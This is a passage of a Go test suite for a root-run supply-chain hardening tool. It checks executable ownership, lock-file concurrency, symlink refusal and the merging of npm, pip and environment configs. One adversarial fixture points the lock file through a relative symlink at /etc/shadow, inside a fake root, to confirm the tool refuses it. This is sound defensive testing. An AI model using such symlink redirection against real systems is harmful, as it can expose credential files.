	want(t, ex.Apply(context.Background(), Options{ReleaseAgeHours: 48, EnvLayer: true}, Facts{}), "created", "created", "updated")
	if tr.Exists("/etc/profile.d/.sch-tmp-0123456789abcdef") {
		t.Fatal("leftover not swept")
	}
}

func TestSelfExe(t *testing.T) {
	tr := testfs.New(t)
	tr.Dirs("/usr/local/bin", "/opt")
	tr.File("/usr/local/bin/sch", selfV1, 0, 0, 0o755)
	tr.File("/usr/local/bin/other", "x", 0, 0, 0o755)
	tr.Dir("/opt/open", 0, 0, 0o777)
	tr.File("/opt/open/sch", selfV1, 0, 0, 0o755)
	tr.Dir("/home", 0, 0, 0o755)
	tr.Dir("/home/u", testfs.UID, testfs.UID, 0o755)
	tr.File("/home/u/sch", selfV1, testfs.UID, testfs.UID, 0o755)
	r, _ := trust.Open(tr.Root)
	defer r.Close()
	info := func(p string) func() (trust.Info, error) {
		return func() (trust.Info, error) {
			st, _ := tr.Stat(p)
			return trust.Info{Dev: uint64(st.Dev), Ino: uint64(st.Ino)}, nil
		}
	}
	h, err := selfExe(r, "/usr/local/bin/sch", info("/usr/local/bin/sch")) // CONTROL
	if err != nil {
		t.Fatal(err)
	}
	h.Close()
	for _, c := range [][3]string{
		{"/usr/local/bin/sch", "/usr/local/bin/other", "not the file at"},
		{"/opt/open/sch", "/opt/open/sch", "writable by others"},
		{"/home/u/sch", "/home/u/sch", "not owned by root"},
	} {
		if h, err := selfExe(r, c[0], info(c[1])); err == nil || !strings.Contains(err.Error(), c[2]) {
			if h != nil {
				h.Close()
			}
			t.Fatalf("%s: %v", c[0], err)
		}
	}
}

// Gather inspects, runs nothing, and judges the tool directories under the
// root policy: a bin directory another account owns yields no tools (M31).
func TestGather(t *testing.T) {
	tr, ex := hostTree(t)
	tr.File("/usr/local/bin/npm", "#!/usr/bin/env node\n", 0, 0, 0o755)
	tr.File("/usr/local/bin/deno", selfV1, 0, 0, 0o755)                   // already our wrapper
	tr.File("/usr/local/bin/pip", "NOT-BINARY-v1", 0, 0, 0o755)           // P2A1-1: same length as selfV1, different SHA-256
	tr.File("/usr/local/bin/bun", "BUN", testfs.UID, testfs.UID, 0o755)   // a user's file in a root dir
	tr.File("/usr/local/bin/bunx", selfV1, testfs.UID, testfs.UID, 0o755) // P1R3-5: user-owned matching bytes must NOT count as wrapped
	tr.File("/usr/local/bin/cargo", selfV1, 0, 0, 0o775)                  // P1R3-5: group-writable matching bytes must NOT count as wrapped
	tr.File("/usr/local/bin/pip3", selfV1, 0, 0, 0o757)                   // P2A1-1: world-writable matching bytes must NOT count as wrapped
	tr.Dir(RootHome, 0, 0, 0o700)                                         // ensure RootHome exists for non-dir probe
	tr.File(RootHome+"/.composer", "not-a-dir\n", testfs.UID, 0, 0o600)   // non-root file at RootHome/.composer must not set flag or open
	tr.Dir("/usr/bin", testfs.UID, testfs.UID, 0o755)                     // a bin directory a user owns
	tr.File("/usr/bin/pip", "PIP", testfs.UID, testfs.UID, 0o755)
	self := func() (*trust.Handle, error) {
		tr.File("/usr/local/bin/sch-self", selfV1, 0, 0, 0o755)
		return ex.Resolver.OpenExec("/usr/local/bin/sch-self", trust.Root())
	}
	f := Gather(ex.Resolver, DefaultAllowlist(), self)
	if string(f.Self) != selfV1 || f.SelfErr != nil {
		t.Fatalf("self %q %v", f.Self, f.SelfErr)
	}
	if f.RootHasDotComposer {
		t.Fatal("regular file at RootHome/.composer reported as directory")
	}
	got := map[string]Tool{}
	for _, tl := range f.Tools {
		got[tl.Path] = tl
	}
	if _, ok := got["/usr/bin/pip"]; ok {
		t.Fatal("a tool in a directory uid 1000 owns was gathered")
	}
	for _, p := range []string{"/usr/local/bin/npm", "/usr/local/bin/pip", "/usr/local/bin/pip3", "/usr/local/bin/bun", "/usr/local/bin/bunx", "/usr/local/bin/cargo", "/usr/local/bin/deno"} { // CONTROL
		if _, ok := got[p]; !ok {
			t.Fatalf("%s not gathered: %+v", p, f.Tools)
		}
	}
	if !got["/usr/local/bin/deno"].Wrapped || got["/usr/local/bin/npm"].Wrapped || got["/usr/local/bin/pip"].Wrapped || got["/usr/local/bin/pip3"].Wrapped || got["/usr/local/bin/bunx"].Wrapped || got["/usr/local/bin/cargo"].Wrapped {
		t.Fatalf("wrapped flags %+v", f.Tools)
	}
	if len(got) != 7 {
		t.Fatalf("tools %+v", f.Tools)
	}
	// P2A1-1: when self fails (f.Self == nil), a 0-byte root tool must NOT report Wrapped=true.
	tr.File("/usr/local/bin/composer", "", 0, 0, 0o755)
	fNoSelf := Gather(ex.Resolver, DefaultAllowlist(), func() (*trust.Handle, error) {
		return nil, os.ErrNotExist
	})
	if fNoSelf.SelfErr == nil || fNoSelf.Self != nil {
		t.Fatalf("expected SelfErr with nil Self, got self=%q err=%v", fNoSelf.Self, fNoSelf.SelfErr)
	}
	for _, tl := range fNoSelf.Tools {
		if tl.Wrapped {
			t.Fatalf("tool %s reported Wrapped=true when Self is nil", tl.Path)
		}
	}
}

// I-g / R3-2: one root run at a time; a second run changes nothing; an
// unprivileged local user holding O_RDONLY LOCK_SH on the 0755 record
// directory cannot block root-apply (the lock is on the 0600 .lock file).
func TestConcurrentRunRefused(t *testing.T) {
	tr, ex := hostTree(t)
	o := Options{ReleaseAgeHours: 48, EnvLayer: true}
	want(t, ex.Apply(context.Background(), o, Facts{}), "created", "created", "updated") // makes RecordDir + .lock
	st, ok := tr.Stat(lockAbs)
	if !ok || st.Uid != 0 || st.Gid != 0 || st.Mode&0o777 != 0o600 {
		t.Fatalf("lock file stat: ok=%v st=%+v", ok, st)
	}
	// Another root run holds LOCK_EX on .lock: blocked.
	fd, err := unix.Open(tr.Path(lockAbs), unix.O_RDWR|unix.O_NOFOLLOW|unix.O_CLOEXEC, 0)
	if err != nil {
		t.Fatal(err)
	}
	if err := unix.Flock(fd, unix.LOCK_EX|unix.LOCK_NB); err != nil {
		unix.Close(fd)
		t.Fatal(err)
	}
	os.Remove(tr.Path(envLayerPath))
	before := tr.Snapshot()
	rs := ex.Apply(context.Background(), o, Facts{})
	want(t, rs, "refused:another sch root-apply is running", "refused:another sch root-apply is running", "refused:another sch root-apply is running")
	// A run with no step takes no lock: it changes nothing either way (I3-b).
	rs0 := ex.Apply(context.Background(), Options{ReleaseAgeHours: 48}, Facts{})
	want(t, rs0, "unchanged")
	tr.SameSnapshot(before)
	unix.Close(fd) // CONTROL: the lock released, the run goes ahead
	want(t, ex.Apply(context.Background(), o, Facts{}), "created", "unchanged", "updated")

	// R3-2: a LOCK_SH held on the 0755 record directory (which any local user
	// can take via O_RDONLY) does NOT block root-apply, and uid 1000 cannot
	// open the 0600 .lock file at all.
	dirFD, err := unix.Open(tr.Path(RecordDir), unix.O_RDONLY|unix.O_DIRECTORY|unix.O_CLOEXEC, 0)
	if err != nil {
		t.Fatal(err)
	}
	defer unix.Close(dirFD)
	if err := unix.Flock(dirFD, unix.LOCK_SH|unix.LOCK_NB); err != nil {
		t.Fatal(err)
	}
	os.Remove(tr.Path(envLayerPath))
	want(t, ex.Apply(context.Background(), o, Facts{}), "created", "unchanged", "updated")
	out, err := testfs.RunAs(t, testfs.UID, testfs.UserGID, "TestHelperTryOpenLock", tr.Path(lockAbs))
	if err != nil || !strings.Contains(out, "LOCK-EACCES") {
		t.Fatalf("uid 1000 opened 0600 .lock: err=%v out=%s", err, out)
	}
}

// TestHelperTryOpenLock runs as uid 1000 to prove the 0600 lock file cannot be
// opened or locked by an unprivileged account (R3-2).
func TestHelperTryOpenLock(t *testing.T) {
	args := testfs.ChildArgs(t)
	fd, err := unix.Open(args[0], unix.O_RDONLY|unix.O_CLOEXEC, 0)
	switch {
	case err == nil:
		unix.Close(fd)
		fmt.Println("LOCK-OPENED")
	case errors.Is(err, unix.EACCES):
		fmt.Println("LOCK-EACCES") // only EACCES counts: ENOENT would mean a wrong path (I4-d)
	default:
		fmt.Println("LOCK-OTHER", err)
	}
}

// N20 / I3-b: lock() and loadRecord() refuse when RecordDir's parent or RecordDir
// resolves through a symlink outside the allowlist, or when .lock is a link or
// group/other-readable.
func TestLockDirectoryAdversarial(t *testing.T) {
	o := Options{ReleaseAgeHours: 48, EnvLayer: true}
	t.Run("parent symlink outside allowlist", func(t *testing.T) {
		tr, ex := hostTree(t)
		tr.Dirs("/srv/fake")
		os.Remove(tr.Path(recordParent))
		tr.Link(recordParent, "/srv/fake", 0, 0)
		before := tr.Snapshot()
		rs := ex.Apply(context.Background(), o, Facts{})
		want(t, rs, "refused:resolves to /srv/fake", "refused:resolves to /srv/fake", "refused:resolves to /srv/fake")
		tr.SameSnapshot(before)
	})
	t.Run("RecordDir is a symlink", func(t *testing.T) {
		tr, ex := hostTree(t)
		tr.Dirs("/srv/fake")
		tr.Link(RecordDir, "/srv/fake", 0, 0)
		before := tr.Snapshot()
		rs := ex.Apply(context.Background(), o, Facts{})
		want(t, rs, "refused:not to the allowlisted directory", "refused:not to the allowlisted directory", "refused:not to the allowlisted directory")
		tr.SameSnapshot(before)
	})
	t.Run("lock file is a symlink or group-readable", func(t *testing.T) {
		tr, ex := hostTree(t)
		tr.Dir(RecordDir, 0, 0, 0o755)
		tr.Link(lockAbs, "../../../etc/shadow", 0, 0) // relative: a regression stays in the fake root (rule 2.5)
		rs := ex.Apply(context.Background(), o, Facts{})
		want(t, rs, "refused:the lock file:", "refused:the lock file:", "refused:the lock file:")
		os.Remove(tr.Path(lockAbs))
		tr.File(lockAbs, "", 0, 0, 0o644)
		rs = ex.Apply(context.Background(), o, Facts{})
		want(t, rs, "refused:the lock file", "refused:the lock file", "refused:the lock file")
	})
}

// TestRootConfigsAndMerges verifies the full root config surface: /etc/npmrc
// merge preserving a 0600 corporate token with 0600 backup copy on conflict,
// /usr/etc/npmrc global merge, /etc/environment block merge preserving PATH,
// /etc/pip.conf, /etc/uv/uv.toml, optional /etc/containers/* (--podman),
// RootHome sudo-coverage files (refusing foreign yarn/composer), idempotency,
// and zero-write dry run.
func TestRootConfigsAndMerges(t *testing.T) {
	tr, ex := hostTree(t)
	tr.Dirs(RootHome, "/usr")
	secret := "corp_token_SECRET_XYZ"
	tr.File("/etc/npmrc", "//corp.example/:_authToken="+secret+"\nignore-scripts=false\nprefix=/usr/local\n", 0, 0, 0o600)
	tr.File("/etc/environment", "PATH=\"/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin\"\n", 0, 0, 0o644)
	tr.File(RootHome+"/.yarnrc.yml", "npmAuthToken: "+secret+"\n", 0, 0, 0o600)

	o := Options{
		ReleaseAgeHours: 48,
		Configs:         true,
		EnvLayer:        true,
		Podman:          true,
		NpmGlobalPath:   "/usr/etc/npmrc",
	}
	f := Gather(ex.Resolver, DefaultAllowlist(), func() (*trust.Handle, error) { return nil, fmt.Errorf("none") })
	f.Now = fixedTestNow
	if !f.HasRootHome {
		t.Fatalf("Gather did not find %s", RootHome)
	}

	// Dry run must write nothing and leak no secret.
	ex.DryRun = true
	before := tr.Snapshot()
	dry := ex.Apply(context.Background(), o, f)
	tr.SameSnapshot(before)
	for _, r := range dry {
		if strings.Contains(r.Detail, secret) || strings.Contains(r.Reason, secret) {
			t.Fatalf("secret leaked in dry result %+v", r)
		}
	}

	// Real apply.
	ex.DryRun = false
	rs := ex.Apply(context.Background(), o, f)
	for _, r := range rs {
		if strings.Contains(r.Detail, secret) || strings.Contains(r.Reason, secret) {
			t.Fatalf("secret leaked in result %+v", r)
		}
		if r.Dest == RootHome+"/.yarnrc.yml" {
			if r.Outcome != report.Kept || !strings.Contains(r.Detail, "not ours") {
				t.Fatalf("foreign root yarnrc not kept (D3): %+v", r)
			}
			continue
		}
		if r.Outcome == report.Refused {
			t.Fatalf("unexpected refusal: %+v", r)
		}
	}

	// Verify /etc/npmrc kept corporate token & prefix, dropped ignore-scripts=false, kept 0600 mode, and made 0600 copy.
	npmGot, _ := tr.Read("/etc/npmrc")
	if !strings.Contains(npmGot, secret) || !strings.Contains(npmGot, "prefix=/usr/local") || strings.Contains(npmGot, "ignore-scripts=false") {
		t.Fatalf("/etc/npmrc wrong:\n%s", npmGot)
	}
	if got := ownerOf(t, tr, "/etc/npmrc"); got != (owner{0o600, 0, 0}) {
		t.Fatalf("/etc/npmrc widened from 0600 to %+v", got)
	}
	var npmCopy string
	for _, n := range tr.Entries("/etc") {
		if strings.HasPrefix(n, "npmrc.") && strings.HasSuffix(n, "~") {
			npmCopy = n
		}
	}
	if npmCopy == "" {
		t.Fatalf("no 0600 backup copy made for /etc/npmrc: %v", tr.Entries("/etc"))
	}
	if got := ownerOf(t, tr, "/etc/"+npmCopy); got != (owner{0o600, 0, 0}) {
		t.Fatalf("/etc/%s mode %+v; want 0600 0:0", npmCopy, got)
	}

	// Verify /etc/environment preserved PATH and added block.
	envGot, _ := tr.Read("/etc/environment")
	if !strings.Contains(envGot, "PATH=\"/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin\"\n") || !strings.Contains(envGot, "NPM_CONFIG_IGNORE_SCRIPTS=true\n") {
		t.Fatalf("/etc/environment wrong:\n%s", envGot)
	}

	// Verify /usr/etc/npmrc, /etc/pip.conf, /etc/uv/uv.toml, podman, root cargo cooldown, root composer.
	for _, p := range []string{
		"/usr/etc/npmrc",
		PipConfigDir + "/pip.conf",
		"/etc/uv/uv.toml",
		"/etc/profile.d/supply-chain-hardening.sh",
		"/etc/containers/policy.json",
		"/etc/containers/registries.conf",
		RootHome + "/.cargo/cooldown.toml",
		RootHome + "/.config/composer/config.json",
	} {
		if !tr.Exists(p) {
			t.Fatalf("expected %s to exist", p)
		}
		if got := ownerOf(t, tr, p); got != (owner{0o644, 0, 0}) {
			t.Fatalf("%s owner/mode %+v; want 0644 0:0", p, got)
		}
	}
	// Foreign root yarnrc untouched.
	if y, _ := tr.Read(RootHome + "/.yarnrc.yml"); y != "npmAuthToken: "+secret+"\n" {
		t.Fatalf("foreign root yarnrc modified: %q", y)
	}

	// Second apply is idempotent (every non-refused step is unchanged).
	rs2 := ex.Apply(context.Background(), o, f)
	for _, r := range rs2 {
		if r.Dest == RootHome+"/.yarnrc.yml" {
			continue
		}
		if r.Outcome != string(safefs.Unchanged) {
			t.Fatalf("second apply not idempotent: %+v", r)
		}
	}
}
